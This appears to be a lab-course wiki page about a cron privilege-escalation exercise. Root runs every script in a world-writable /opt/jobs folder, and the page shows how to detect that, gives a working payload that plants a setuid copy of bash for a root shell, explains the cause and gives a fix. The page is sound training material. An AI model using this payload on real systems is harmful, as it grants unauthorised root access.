# C02 · Station C — drop folder · ★★☆☆

> [[Chapter-02-Overview]] · Previous: [[C02-Station-B-Writable-Sourced-Config]] · Next: [[C02-Station-D-Cron-PATH-Hijack]]
> Host: `target-cron` · folder: `/opt/jobs`

Root runs every `*.sh` in this folder. You cannot edit the scripts already there. You can add a new one.

## Spot it

```bash
ls -ld /opt/jobs
ls -la /opt/jobs
grep jobs /etc/cron.d/* /etc/crontab
```

The directory is mode `0777`. The cron command runs the `*.sh` files inside it.

## Do it

```bash
cat > /opt/jobs/zz-pwn.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF
chmod +x /opt/jobs/zz-pwn.sh
```

Wait up to a minute, then `/tmp/rootbash -p`.

The new file must end in `.sh` and be executable. Writing onto an existing root-owned script in that folder fails. Create a new name.

## Why

Write permission on a directory lets you add names. Root's cron executes every matching name.

## Fix

`chmod 755 /opt/jobs` and `chown root:root`. If an app must drop files there, root should not execute them.
